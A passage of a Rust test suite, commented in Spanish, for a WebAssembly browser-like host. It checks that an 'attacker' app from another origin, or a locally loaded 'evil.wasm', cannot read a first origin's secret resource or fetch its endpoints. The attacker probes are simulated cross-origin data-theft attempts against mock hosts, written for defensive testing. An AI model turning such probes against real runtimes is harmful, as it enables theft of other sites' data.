                            (call $log_tag_val (i32.const 73) (i32.const 82) (i64.extend_i32_s (global.get $init_ri))) ;; IR
                            (call $log_tag_val (i32.const 73) (i32.const 83) (global.get $init_rr)) ;; IS
                            (call $log_tag_val (i32.const 73) (i32.const 49) (global.get $init_f1)) ;; I1
                            (call $log_tag_val (i32.const 73) (i32.const 50) (global.get $init_f2)) ;; I2
                            (local.set $ri (call $resource_info (i32.const 0) (i32.const 1152)))
                            (call $log_tag_val (i32.const 70) (i32.const 82) (i64.extend_i32_s (local.get $ri))) ;; FR
                            (if (i32.eq (local.get $ri) (i32.const 1))
                                (then
                                    (local.set $rid (i64.load (i32.const 1152)))
                                    (global.set $fr_req (call $resource_read_start (local.get $rid) (i64.const 0) (i32.const 16)))
                                )
                            )
                            (global.set $ff_req (call $fetch_start (i32.const 1) (i32.const 512) (i32.const {uf_len}) (i32.const 0) (i32.const 0)))
                            (call $log_tag_val (i32.const 70) (i32.const 83) (global.get $ff_req)) ;; FS
                        )
                    )
                    (if (i32.and (i32.eqz (global.get $fr_done)) (i64.gt_s (global.get $fr_req) (i64.const 0)))
                        (then
                            (local.set $pr (call $resource_read_poll (global.get $fr_req) (i32.const 4096) (i32.const 256)))
                            (if (i32.ne (local.get $pr) (i32.const 0))
                                (then
                                    (global.set $fr_done (i32.const 1))
                                    (call $log_tag_val (i32.const 82) (i32.const 80) (i64.extend_i32_s (local.get $pr))) ;; RP
                                    (if (i32.gt_s (local.get $pr) (i32.const 0))
                                        (then (drop (call $log (i32.const 4096) (local.get $pr))))
                                    )
                                )
                            )
                        )
                    )
                    (if (i32.and (i32.eqz (global.get $ff_done)) (i64.gt_s (global.get $ff_req) (i64.const 0)))
                        (then
                            (local.set $pf (call $fetch_poll (global.get $ff_req) (i32.const 8192) (i32.const 256)))
                            (if (i32.ne (local.get $pf) (i32.const 0))
                                (then
                                    (global.set $ff_done (i32.const 1))
                                    (call $log_tag_val (i32.const 70) (i32.const 80) (i64.extend_i32_s (local.get $pf))) ;; FP
                                )
                            )
                        )
                    )
                )
            )"#
        );
        wat::parse_str(&src).expect("WAT válido para or01")
    }

    fn parse_tag(logs: &[String], tag: &str) -> Option<i64> {
        let prefix = format!("{tag}=");
        logs.iter()
            .find_map(|l| l.strip_prefix(&prefix)?.parse::<i64>().ok())
    }

    fn step_collect_logs(
        host: &wasos_app::Host,
        sid: wasos_protocol::SessionId,
        inst: wasos_protocol::AbiInstanceId,
        surf: wasos_protocol::SurfaceId,
        iters: u64,
    ) -> Vec<String> {
        let mut all = Vec::new();
        for i in 0..iters {
            let rep = host
                .step_interactive_session(sid, inst, surf, 16, 100 + i * 16)
                .expect("frame válido");
            all.extend(rep.logs);
            if parse_tag(&all, "RP").is_some() && parse_tag(&all, "FP").is_some() {
                break;
            }
            thread::sleep(Duration::from_millis(5));
        }
        all
    }

    pub fn navigation_init_stale_origin_attack() {
        let pki = TestPki::generate_multi(
            "a.wasos.local",
            &["a.wasos.local", "b.wasos.local", "c.wasos.local"],
        );
        let secret_resource = b"SECRET-A-RESDATA".to_vec();
        let mut pack_a = Vec::new();
        let res_url_raw = "https://a.wasos.local/assets/secret.bao";
        let res_url = NetUrl::parse_https(res_url_raw).unwrap();
        let (idx_a, root_a) = publish_bao(&res_url, &secret_resource, &mut pack_a).unwrap();
        let root_a = Blake3Hash(*root_a.as_bytes());

        let range_calls = Arc::new(AtomicUsize::new(0));
        let range_bytes = Arc::new(AtomicUsize::new(0));
        let fetch_calls = Arc::new(Mutex::new(Vec::<String>::new()));
        let fetch_bytes = Arc::new(AtomicUsize::new(0));

        let mut routes_a = BTreeMap::new();
        let app_a_wasm = or01_probe_wasm(
            1,
            "/api/secret",
            "https://c.wasos.local/granted",
            "/api/secret",
            false,
        );
        routes_a.insert(
            "/a.wasm".to_owned(),
            TestHttpResponse::Ok {
                content_type: "application/wasm".to_owned(),
                body: app_a_wasm,
            },
        );
        let server_a = TestTlsServer::start_router(&pki, routes_a);
        let port_a = server_a.addr().port();

        let mut fetch_responses = BTreeMap::new();
        fetch_responses.insert(
            "a.wasos.local/api/secret".to_owned(),
            b"TOP-SECRET-A".to_vec(),
        );
        fetch_responses.insert("c.wasos.local/granted".to_owned(), b"GRANTED-C".to_vec());
        fetch_responses.insert("b.wasos.local/api/data".to_owned(), b"DATA-FROM-B".to_vec());
        let mut dns_entries = BTreeMap::new();
        dns_entries.insert(
            "a.wasos.local".to_owned(),
            vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34))],
        );
        dns_entries.insert(
            "b.wasos.local".to_owned(),
            vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 35))],
        );
        dns_entries.insert(
            "c.wasos.local".to_owned(),
            vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 36))],
        );

        let host = wasos_app::boot().unwrap();
        host.add_https_trusted_ca(pki.ca_der.clone()).unwrap();
        host.set_net_fetch_dns_resolver(Arc::new(MockDns {
            entries: dns_entries,
        }))
        .unwrap();
        host.set_net_fetch_transport(Arc::new(CountingFetchTransport {
            responses: fetch_responses,
            calls: Arc::clone(&fetch_calls),
            bytes: Arc::clone(&fetch_bytes),
        }))
        .unwrap();

        let origin_a = VerifiedOrigin::https("a.wasos.local", Some(port_a)).unwrap();
        let tab = host.open_tab(origin_a.clone()).unwrap();
        let sid = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 48, 16, 16).unwrap())
            .unwrap();

        // 1. Iniciar app A y confirmar lectura y fetch autorizados (evitar falsos positivos).
        let url_a = format!("https://a.wasos.local:{port_a}/a.wasm");
        let app_a = host
            .navigate_and_load_wasm(sid, server_a.addr(), &url_a, 16, 16, None, None)
            .unwrap();
        let entry_a = host.nav_current(sid).unwrap().unwrap();
        let res_a = host
            .register_verified_resource_with_transport(
                sid,
                &entry_a.origin,
                entry_a.generation,
                res_url,
                root_a,
                secret_resource.len() as u64,
                &idx_a,
                Arc::new(CountingRangeTransport {
                    data: pack_a,
                    calls: Arc::clone(&range_calls),
                    bytes: Arc::clone(&range_bytes),
                }),
            )
            .unwrap();
        host.allow_net_destination(sid, "c.wasos.local", 443)
            .unwrap();

        let logs_a = step_collect_logs(&host, sid, app_a.instance, surf, 40);
        assert_eq!(
            parse_tag(&logs_a, "FR"),
            Some(1),
            "A debe ver su recurso: {logs_a:?}"
        );
        assert_eq!(
            parse_tag(&logs_a, "RP"),
            Some(16),
            "A debe leer su recurso: {logs_a:?}"
        );
        assert!(
            parse_tag(&logs_a, "FS").unwrap() > 0,
            "A debe iniciar fetch: {logs_a:?}"
        );
        assert!(
            parse_tag(&logs_a, "FP").unwrap() > 0,
            "A debe completar fetch: {logs_a:?}"
        );
        assert!(range_calls.load(Ordering::Acquire) > 0);
        assert!(range_bytes.load(Ordering::Acquire) > 0);
        assert!(!fetch_calls.lock().unwrap().is_empty());
        assert!(fetch_bytes.load(Ordering::Acquire) > 0);

        // Snapshot de contadores antes del ataque desde init de B.
        let rc_before = range_calls.load(Ordering::Acquire);
        let rb_before = range_bytes.load(Ordering::Acquire);
        let fc_before = fetch_calls.lock().unwrap().len();
        let fb_before = fetch_bytes.load(Ordering::Acquire);
        let hist_before = host.nav_history_len(sid).unwrap();

        // 2. App B (otro origen) intenta usar en wasos_init el recurso de A y destinos de A.
        let attacker_url_a = format!("https://a.wasos.local:{port_a}/api/secret");
        let attacker_wasm = or01_probe_wasm(
            res_a.0,
            &attacker_url_a,
            "https://c.wasos.local/granted",
            "/api/data",
            false,
        );
        let attacker_trap_wasm = or01_probe_wasm(
            res_a.0,
            &attacker_url_a,
            "https://c.wasos.local/granted",
            "/api/data",
            true,
        );
        let mut routes_b = BTreeMap::new();
        routes_b.insert(
            "/attack.wasm".to_owned(),
            TestHttpResponse::Ok {
                content_type: "application/wasm".to_owned(),
                body: attacker_wasm,
            },
        );
        routes_b.insert(
            "/attack_trap.wasm".to_owned(),
            TestHttpResponse::Ok {
                content_type: "application/wasm".to_owned(),
                body: attacker_trap_wasm,
            },
        );
        let server_b = TestTlsServer::start_router(&pki, routes_b);
        let port_b = server_b.addr().port();

        // 2a. Ataque con trap en wasos_init: cero bytes, cero peticiones, A sigue intacto.
        let url_b_trap = format!("https://b.wasos.local:{port_b}/attack_trap.wasm");
        let err = host
            .navigate_and_load_wasm(
                sid,
                server_b.addr(),
                &url_b_trap,
                16,
                16,
                None,
                Some(app_a.instance),
            )
            .unwrap_err();
        assert_eq!(err, LoadError::Abi(AbiError::ExecutionFailed));
        assert_eq!(
            range_calls.load(Ordering::Acquire),
            rc_before,
            "cero lecturas de A durante init trap de B"
        );
        assert_eq!(
            range_bytes.load(Ordering::Acquire),
            rb_before,
            "cero bytes de A durante init trap de B"
        );
        assert_eq!(
            fetch_calls.lock().unwrap().len(),
            fc_before,
            "cero peticiones de red durante init trap de B"
        );
        assert_eq!(
            fetch_bytes.load(Ordering::Acquire),
            fb_before,
            "cero bytes de red durante init trap de B"
        );
        assert_eq!(host.nav_current(sid).unwrap().unwrap(), entry_a);
        assert_eq!(host.nav_history_len(sid).unwrap(), hist_before);
        assert_eq!(host.abi_stats().unwrap().active_instances, 1);
        assert_eq!(host.blocks_async_stats().unwrap().inflight_reads, 0);
        assert_eq!(host.fetch_stats().unwrap().inflight_requests, 0);

        // 2b. Ataque sin trap en wasos_init: init recibe denegaciones, cero fugas, primer frame confirmado usa B.
        let url_b = format!("https://b.wasos.local:{port_b}/attack.wasm");
        let app_b = host
            .navigate_and_load_wasm(
                sid,
                server_b.addr(),
                &url_b,
                16,
                16,
                None,
                None, // Dejar app_a vivo adrede para probar que no puede reactivarse con vínculo de B.
            )
            .unwrap();
        assert_eq!(
            range_calls.load(Ordering::Acquire),
            rc_before,
            "cero lecturas de A en init de B"
        );
        assert_eq!(
            range_bytes.load(Ordering::Acquire),
            rb_before,
            "cero bytes de A en init de B"
        );
        assert_eq!(
            fetch_calls.lock().unwrap().len(),
            fc_before,
            "cero peticiones en init de B"
        );
        assert_eq!(
            fetch_bytes.load(Ordering::Acquire),
            fb_before,
            "cero bytes de red en init de B"
        );

        // Instancia antigua A NO puede ejecutarse con el nuevo vínculo de B.
        assert_eq!(
            host.step_interactive_session(sid, app_a.instance, surf, 16, 500),
            Err(AbiError::WrongOwner)
        );
        assert_eq!(
            host.step_abi_app(sid, app_a.instance, 16, 500, vec![]),
            Err(AbiError::WrongOwner)
        );
        host.destroy_abi_app(sid, app_a.instance).unwrap();
        assert_eq!(host.abi_stats().unwrap().active_instances, 1);

        // Primer frame confirmado de B: init fue denegado y fetch relativo usa origen B.
        let logs_b = step_collect_logs(&host, sid, app_b.instance, surf, 40);
        assert!(
            parse_tag(&logs_b, "IR").unwrap() < 0,
            "resource_info en init debe fallar: {logs_b:?}"
        );
        assert!(
            parse_tag(&logs_b, "IS").unwrap() < 0,
            "resource_read_start en init debe fallar: {logs_b:?}"
        );
        assert!(
            parse_tag(&logs_b, "I1").unwrap() < 0,
            "fetch origen A en init debe fallar: {logs_b:?}"
        );
        assert!(
            parse_tag(&logs_b, "I2").unwrap() < 0,
            "fetch grant A en init debe fallar: {logs_b:?}"
        );
        assert_eq!(
            parse_tag(&logs_b, "FR"),
            Some(-3),
            "B no debe ver recursos de A: {logs_b:?}"
        );
        assert!(
            parse_tag(&logs_b, "FS").unwrap() > 0,
            "B sí puede fetch mismo origen tras confirmar: {logs_b:?}"
        );
        assert!(
            parse_tag(&logs_b, "FP").unwrap() > 0,
            "fetch de B debe completar: {logs_b:?}"
        );
        let recorded_calls = fetch_calls.lock().unwrap().clone();
        assert!(
            recorded_calls[fc_before..]
                .iter()
                .all(|k| k.starts_with("b.wasos.local/")),
            "solo debe haberse llamado a origen B: {:?}",
            &recorded_calls[fc_before..]
        );

        // 3. load_wasm_without_nav con URL distinta de la entrada vigente debe fallar.
        let fc_mismatch = fetch_calls.lock().unwrap().len();
        let mismatch = host.load_wasm_without_nav(
            sid,
            server_a.addr(),
            &url_a,
            16,
            16,
            None,
            Some(app_b.instance),
        );
        assert_eq!(mismatch, Err(LoadError::Nav(NavError::StaleGeneration)));
        assert_eq!(fetch_calls.lock().unwrap().len(), fc_mismatch);
        assert_eq!(host.abi_stats().unwrap().active_instances, 1);

        // 4. Ataque desde carga local (misma función Host::load_local_wasm usada por desktop.rs).
        let rc_local = range_calls.load(Ordering::Acquire);
        let rb_local = range_bytes.load(Ordering::Acquire);
        let fc_local = fetch_calls.lock().unwrap().len();
        let fb_local = fetch_bytes.load(Ordering::Acquire);
        let entry_b = host.nav_current(sid).unwrap().unwrap();
        let hist_b = host.nav_history_len(sid).unwrap();
        let local_trap_wasm = or01_probe_wasm(
            res_a.0,
            &attacker_url_a,
            "https://c.wasos.local/granted",
            &attacker_url_a,
            true,
        );
        let local_origin = VerifiedOrigin::local("evil.wasm").unwrap();
        assert_eq!(
            host.load_local_wasm(
                sid,
                local_origin.clone(),
                &local_trap_wasm,
                16,
                16,
                Some(app_b.instance),
            ),
            Err(LoadError::Abi(AbiError::ExecutionFailed))
        );
        assert_eq!(range_calls.load(Ordering::Acquire), rc_local);
        assert_eq!(range_bytes.load(Ordering::Acquire), rb_local);
        assert_eq!(fetch_calls.lock().unwrap().len(), fc_local);
        assert_eq!(fetch_bytes.load(Ordering::Acquire), fb_local);
        assert_eq!(host.nav_current(sid).unwrap().unwrap(), entry_b);
        assert_eq!(host.nav_history_len(sid).unwrap(), hist_b);
        assert_eq!(host.abi_stats().unwrap().active_instances, 1);

        let local_probe_wasm = or01_probe_wasm(
            res_a.0,
            &attacker_url_a,
            "https://c.wasos.local/granted",
            &attacker_url_a,
            false,
        );
        let local_app = host
            .load_local_wasm(
                sid,
                local_origin.clone(),
                &local_probe_wasm,
                16,
                16,
                Some(app_b.instance),
            )
            .unwrap();
        assert_eq!(local_app.origin, local_origin);
        assert_eq!(range_calls.load(Ordering::Acquire), rc_local);
        assert_eq!(range_bytes.load(Ordering::Acquire), rb_local);
        assert_eq!(fetch_calls.lock().unwrap().len(), fc_local);
        assert_eq!(fetch_bytes.load(Ordering::Acquire), fb_local);
        let logs_local = step_collect_logs(&host, sid, local_app.instance, surf, 20);
        assert!(parse_tag(&logs_local, "IR").unwrap() < 0);
        assert!(parse_tag(&logs_local, "IS").unwrap() < 0);
        assert!(parse_tag(&logs_local, "I1").unwrap() < 0);
        assert!(parse_tag(&logs_local, "I2").unwrap() < 0);
        assert_eq!(parse_tag(&logs_local, "FR"), Some(-3));
        assert!(parse_tag(&logs_local, "FS").unwrap() < 0);
        assert_eq!(fetch_calls.lock().unwrap().len(), fc_local);

        // 5. Reload fallido tras nav_reload deja la instancia previa invalidada.
        let app_b2 = host
            .navigate_and_load_wasm(
                sid,
                server_b.addr(),
                &url_b,
                16,
                16,
                None,
                Some(local_app.instance),
            )
            .unwrap();
        let _reloaded = host.nav_reload(sid).unwrap();
        let reload_mismatch = host.load_wasm_without_nav(
            sid,
            server_b.addr(),
            &url_b_trap,
            16,
            16,
            None,
            Some(app_b2.instance),
        );
        assert_eq!(
            reload_mismatch,
            Err(LoadError::Nav(NavError::StaleGeneration))
        );
        assert_eq!(
            host.step_interactive_session(sid, app_b2.instance, surf, 16, 900),
            Err(AbiError::WrongOwner)
        );
        host.destroy_abi_app(sid, app_b2.instance).unwrap();
        assert_eq!(host.abi_stats().unwrap().active_instances, 0);
        assert_eq!(host.blocks_async_stats().unwrap().inflight_reads, 0);
        assert_eq!(host.fetch_stats().unwrap().inflight_requests, 0);
    }

    pub fn navigation_instance_binding() {
        let pki = TestPki::generate_multi("a.wasos.local", &["a.wasos.local", "b.wasos.local"]);
        let data_a = b"RESOURCE-A-VALID".to_vec();
        let data_b = b"RESOURCE-B-VALID".to_vec();
        let url_res_a = NetUrl::parse_https("https://a.wasos.local/assets/a.bao").unwrap();
        let url_res_b = NetUrl::parse_https("https://b.wasos.local/assets/b.bao").unwrap();
        let mut pack_a = Vec::new();
        let (idx_a, root_a) = publish_bao(&url_res_a, &data_a, &mut pack_a).unwrap();
        let root_a = Blake3Hash(*root_a.as_bytes());
        let mut pack_b = Vec::new();
        let (idx_b, root_b) = publish_bao(&url_res_b, &data_b, &mut pack_b).unwrap();
        let root_b = Blake3Hash(*root_b.as_bytes());

        let range_calls_a = Arc::new(AtomicUsize::new(0));
        let range_bytes_a = Arc::new(AtomicUsize::new(0));
        let range_calls_b = Arc::new(AtomicUsize::new(0));
        let range_bytes_b = Arc::new(AtomicUsize::new(0));
        let fetch_calls = Arc::new(Mutex::new(Vec::<String>::new()));
        let fetch_bytes = Arc::new(AtomicUsize::new(0));

        let mut routes_a = BTreeMap::new();
        routes_a.insert(
            "/a.wasm".to_owned(),
            TestHttpResponse::Ok {
                content_type: "application/wasm".to_owned(),
                body: or01_probe_wasm(1, "/api/a", "/api/a", "/api/a", false),
            },
        );
        let server_a = TestTlsServer::start_router(&pki, routes_a);
        let port_a = server_a.addr().port();

        let mut routes_b = BTreeMap::new();
        routes_b.insert(
            "/b.wasm".to_owned(),
            TestHttpResponse::Ok {
                content_type: "application/wasm".to_owned(),
                body: or01_probe_wasm(1, "/api/b", "/api/b", "/api/b", false),
            },
        );
        let server_b = TestTlsServer::start_router(&pki, routes_b);
        let port_b = server_b.addr().port();

        let mut fetch_responses = BTreeMap::new();
        fetch_responses.insert("a.wasos.local/api/a".to_owned(), b"PAYLOAD-A".to_vec());
        fetch_responses.insert("b.wasos.local/api/b".to_owned(), b"PAYLOAD-B".to_vec());
        let mut dns_entries = BTreeMap::new();
        dns_entries.insert(
            "a.wasos.local".to_owned(),
            vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34))],
        );
        dns_entries.insert(
            "b.wasos.local".to_owned(),
            vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 35))],
        );

        let host = wasos_app::boot().unwrap();
        host.add_https_trusted_ca(pki.ca_der.clone()).unwrap();
        host.set_net_fetch_dns_resolver(Arc::new(MockDns {
            entries: dns_entries,
        }))
        .unwrap();
        host.set_net_fetch_transport(Arc::new(CountingFetchTransport {
            responses: fetch_responses,
            calls: Arc::clone(&fetch_calls),
            bytes: Arc::clone(&fetch_bytes),
        }))
        .unwrap();

        let origin_a = VerifiedOrigin::https("a.wasos.local", Some(port_a)).unwrap();
        let origin_b = VerifiedOrigin::https("b.wasos.local", Some(port_b)).unwrap();
        let tab = host.open_tab(origin_a.clone()).unwrap();
        let sid = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 48, 16, 16).unwrap())
            .unwrap();

        // 1. Carga web A -> init provisional denegado, primer frame confirmado usa origen/recurso A.
        let url_a = format!("https://a.wasos.local:{port_a}/a.wasm");
        let app_a = host
            .navigate_and_load_wasm(sid, server_a.addr(), &url_a, 16, 16, None, None)
            .unwrap();
        assert_eq!(app_a.origin, origin_a);
        let entry_a = host.nav_current(sid).unwrap().unwrap();
        assert_eq!(entry_a.origin, origin_a);
        host.register_verified_resource_with_transport(
            sid,
            &entry_a.origin,
            entry_a.generation,
            url_res_a.clone(),
            root_a,
            data_a.len() as u64,
            &idx_a,
            Arc::new(CountingRangeTransport {
                data: pack_a.clone(),
                calls: Arc::clone(&range_calls_a),
                bytes: Arc::clone(&range_bytes_a),
            }),
        )
        .unwrap();
        let logs_a = step_collect_logs(&host, sid, app_a.instance, surf, 40);
        assert!(parse_tag(&logs_a, "IR").unwrap() < 0);
        assert!(parse_tag(&logs_a, "I1").unwrap() < 0);
        assert_eq!(parse_tag(&logs_a, "FR"), Some(1));
        assert_eq!(parse_tag(&logs_a, "RP"), Some(16));
        assert!(logs_a.iter().any(|l| l == "RESOURCE-A-VALID"));
        assert!(parse_tag(&logs_a, "FP").unwrap() > 0);
        assert_eq!(
            fetch_calls.lock().unwrap().last().map(String::as_str),
            Some("a.wasos.local/api/a")
        );

        // 2. Navegación web a origen B -> sustituye a A, primer frame usa origen/recurso B.
        let url_b = format!("https://b.wasos.local:{port_b}/b.wasm");
        let app_b = host
            .navigate_and_load_wasm(
                sid,
                server_b.addr(),
                &url_b,
                16,
                16,
                None,
                Some(app_a.instance),
            )
            .unwrap();
        assert_eq!(app_b.origin, origin_b);
        assert_eq!(
            host.destroy_abi_app(sid, app_a.instance),
            Err(AbiError::InstanceNotFound)
        );
        let entry_b = host.nav_current(sid).unwrap().unwrap();
        assert_eq!(entry_b.origin, origin_b);
        assert!(entry_b.generation > entry_a.generation);
        host.register_verified_resource_with_transport(
            sid,
            &entry_b.origin,
            entry_b.generation,
            url_res_b.clone(),
            root_b,
            data_b.len() as u64,
            &idx_b,
            Arc::new(CountingRangeTransport {
                data: pack_b.clone(),
                calls: Arc::clone(&range_calls_b),
                bytes: Arc::clone(&range_bytes_b),
            }),
        )
        .unwrap();
        let logs_b = step_collect_logs(&host, sid, app_b.instance, surf, 40);
        assert!(parse_tag(&logs_b, "IR").unwrap() < 0);
        assert!(parse_tag(&logs_b, "I1").unwrap() < 0);
        assert_eq!(parse_tag(&logs_b, "FR"), Some(1));
        assert_eq!(parse_tag(&logs_b, "RP"), Some(16));
        assert!(logs_b.iter().any(|l| l == "RESOURCE-B-VALID"));
        assert!(parse_tag(&logs_b, "FP").unwrap() > 0);
        assert_eq!(
            fetch_calls.lock().unwrap().last().map(String::as_str),
            Some("b.wasos.local/api/b")
        );

        // 3. Recarga de B -> nueva generación, mismo origen y primer frame válido.
        let reloaded_b = host.nav_reload(sid).unwrap();
        assert_eq!(reloaded_b.origin, origin_b);
        assert!(reloaded_b.generation > entry_b.generation);
        let app_b_reload = host
            .load_wasm_without_nav(
                sid,
                server_b.addr(),
                &url_b,
                16,
                16,
                Some(app_b.hash),
                Some(app_b.instance),
            )
            .unwrap();
        assert_eq!(app_b_reload.origin, origin_b);
        host.register_verified_resource_with_transport(
            sid,
            &reloaded_b.origin,
            reloaded_b.generation,
            url_res_b,
            root_b,
            data_b.len() as u64,
            &idx_b,
            Arc::new(CountingRangeTransport {
                data: pack_b,
                calls: Arc::clone(&range_calls_b),
                bytes: Arc::clone(&range_bytes_b),
            }),
        )
        .unwrap();
        let logs_reload = step_collect_logs(&host, sid, app_b_reload.instance, surf, 40);
        assert_eq!(parse_tag(&logs_reload, "FR"), Some(1));
        assert!(logs_reload.iter().any(|l| l == "RESOURCE-B-VALID"));
        assert!(parse_tag(&logs_reload, "FP").unwrap() > 0);

        // 4. Retorno a A (nav_back + load_wasm_without_nav) -> recupera origen A con nueva generación.
        let back_a = host.nav_back(sid).unwrap().unwrap();
        assert_eq!(back_a.origin, origin_a);
        assert_eq!(back_a.route.path(), "/a.wasm");
        assert!(back_a.generation > reloaded_b.generation);
        let app_a_back = host
            .load_wasm_without_nav(
                sid,
                server_a.addr(),
                &url_a,
                16,
                16,
                Some(app_a.hash),
                Some(app_b_reload.instance),
            )
            .unwrap();
        assert_eq!(app_a_back.origin, origin_a);
        host.register_verified_resource_with_transport(
            sid,
            &back_a.origin,
            back_a.generation,
            url_res_a,
            root_a,
            data_a.len() as u64,
            &idx_a,
            Arc::new(CountingRangeTransport {
                data: pack_a,
                calls: Arc::clone(&range_calls_a),
                bytes: Arc::clone(&range_bytes_a),
            }),
        )
        .unwrap();
        let logs_back = step_collect_logs(&host, sid, app_a_back.instance, surf, 40);
        assert_eq!(parse_tag(&logs_back, "FR"), Some(1));
        assert!(logs_back.iter().any(|l| l == "RESOURCE-A-VALID"));
        assert!(parse_tag(&logs_back, "FP").unwrap() > 0);
        assert_eq!(
            fetch_calls.lock().unwrap().last().map(String::as_str),
            Some("a.wasos.local/api/a")
        );

        // 5. Carga local mediante Host::load_local_wasm -> origen local, sin recursos web ni red implícita.
        let local_origin = VerifiedOrigin::local("tool.wasm").unwrap();
        let local_wasm = or01_probe_wasm(
            1,
            &format!("https://a.wasos.local:{port_a}/api/a"),
            &format!("https://b.wasos.local:{port_b}/api/b"),
            &format!("https://a.wasos.local:{port_a}/api/a"),
            false,
        );
        let fc_before_local = fetch_calls.lock().unwrap().len();
        let local_app = host
            .load_local_wasm(
                sid,
                local_origin.clone(),
                &local_wasm,
                16,
                16,
                Some(app_a_back.instance),
            )
            .unwrap();
        assert_eq!(local_app.origin, local_origin);
        assert_eq!(host.nav_current(sid).unwrap().unwrap().origin, local_origin);
        assert_eq!(
            host.nav_current(sid).unwrap().unwrap().route.path(),
            "/local.wasm"
        );
        assert_eq!(host.blocks_async_stats().unwrap().active_resources, 0);
        let logs_local = step_collect_logs(&host, sid, local_app.instance, surf, 20);
        assert!(parse_tag(&logs_local, "IR").unwrap() < 0);
        assert_eq!(parse_tag(&logs_local, "FR"), Some(-3));
        assert!(parse_tag(&logs_local, "FS").unwrap() < 0);
        assert_eq!(fetch_calls.lock().unwrap().len(), fc_before_local);
        assert_eq!(host.abi_stats().unwrap().active_instances, 1);
    }
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input",
    feature = "blocks",
    feature = "net"
))]
#[test]
fn navigation_instance_binding() {
    or01_suite::navigation_instance_binding();
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input",
    feature = "blocks",
    feature = "net"
))]
#[test]
fn navigation_init_stale_origin_attack() {
    or01_suite::navigation_init_stale_origin_attack();
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input"
))]
mod pub_ux_suite {
    use std::collections::BTreeMap;
    use std::path::PathBuf;
    use std::process::Command;
    use wasos_https::local_server::LocalDirTlsServer;
    use wasos_https::test_support::{TestHttpResponse, TestPki, TestTlsServer};
    use wasos_protocol::{
        AbiError, ColorRgba, InputEvent, KeyAction, LoadError, Rect, VerifiedOrigin,
    };

    struct TempDir(PathBuf);

    impl Drop for TempDir {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    fn compile_minimal_app(tag: &str) -> (TempDir, Vec<u8>) {
        let dir = std::env::temp_dir().join(format!("wasos-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let src = dir.join("main.rs");
        let wasm = dir.join("app.wasm");
        std::fs::write(
            &src,
            r#"#![no_std]
use core::cell::UnsafeCell;
use core::panic::PanicInfo;
#[panic_handler]
fn panic(_: &PanicInfo) -> ! { loop {} }
#[link(wasm_import_module = "wasos_v1")]
unsafe extern "C" {
    fn surface_present(ptr: i32, width: i32, height: i32) -> i32;
    fn input_poll(out_ptr: i32) -> i32;
}
struct Cell<T>(UnsafeCell<T>);
unsafe impl<T> Sync for Cell<T> {}
static FB: Cell<[u32; 16 * 16]> = Cell(UnsafeCell::new([0; 16 * 16]));
static COLOR: Cell<u32> = Cell(UnsafeCell::new(0xFF_00_00_FF));
#[unsafe(no_mangle)]
pub extern "C" fn wasos_init(_w: i32, _h: i32) {}
#[unsafe(no_mangle)]
pub extern "C" fn wasos_frame(_dt_ms: i32) {
    let mut ev = [0u32; 4];
    unsafe {
        while input_poll(ev.as_mut_ptr() as i32) == 1 {
            if ev[0] == 1 {
                *COLOR.0.get() = 0xFF_00_FF_00;
            }
        }
        let c = *COLOR.0.get();
        let fb = &mut *FB.0.get();
        for p in fb.iter_mut() { *p = c; }
        surface_present(fb.as_ptr() as i32, 16, 16);
    }
}
"#,
        )
        .unwrap();
        let status = Command::new("rustc")
            .args([
                "--edition=2024",
                "--target",
                "wasm32-unknown-unknown",
                "--crate-type",
                "cdylib",
                "-C",
                "opt-level=s",
                "-C",
                "panic=abort",
                "-C",
                "strip=symbols",
            ])
            .arg(&src)
            .arg("-o")
            .arg(&wasm)
            .status()
            .expect("rustc disponible para PUB01");
        assert!(status.success(), "falló la compilación de app mínima");
        let bytes = std::fs::read(&wasm).unwrap();
        (TempDir(dir), bytes)
    }

    pub fn publish_minimal_wasm() {
        let (tmp, _bytes) = compile_minimal_app("pub01-min");
        let server =
            LocalDirTlsServer::start(tmp.0.clone(), "pub.wasos.local", &[], 0, false).unwrap();
        let port = server.addr().port();

        let host = wasos_app::boot().unwrap();
        host.add_https_trusted_ca(server.ca_der().to_vec()).unwrap();
        let tab = host
            .open_tab(VerifiedOrigin::https("pub.wasos.local", Some(port)).unwrap())
            .unwrap();
        let sid = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 48, 16, 16).unwrap())
            .unwrap();
        host.focus_session(sid).unwrap();

        let url = format!("https://pub.wasos.local:{port}/app.wasm");
        let loaded = host
            .navigate_and_load_wasm(sid, server.addr(), &url, 16, 16, None, None)
            .unwrap();

        // Sin manifiesto opcional (.wasman) la app funciona normalmente.
        let app_url = wasos_protocol::NetUrl::parse_https(&url).unwrap();
        assert_eq!(
            host.nav_current(sid).unwrap().unwrap().origin,
            VerifiedOrigin::https("pub.wasos.local", Some(port)).unwrap()
        );
        let _ = app_url;

        host.step_interactive_session(sid, loaded.instance, surf, 16, 100)
            .unwrap();
        assert_eq!(
            host.surface_pixel(sid, surf, 0, 0),
            Ok(Some(ColorRgba::new(255, 0, 0, 255)))
        );

        host.dispatch_input(InputEvent::Key {
            action: KeyAction::Down,
            code: 32,
            scancode: 0,
            mods: 0,
        })
        .unwrap();
        host.step_interactive_session(sid, loaded.instance, surf, 16, 116)
            .unwrap();
        assert_eq!(
            host.surface_pixel(sid, surf, 0, 0),
            Ok(Some(ColorRgba::new(0, 255, 0, 255)))
        );
        assert!(host.destroy_abi_app(sid, loaded.instance).is_ok());
    }

    pub fn publish_unknown_import() {
        let unknown = wat::parse_str(
            r#"(module
                (import "env" "unknown_entry" (func $bad))
                (memory (export "memory") 1)
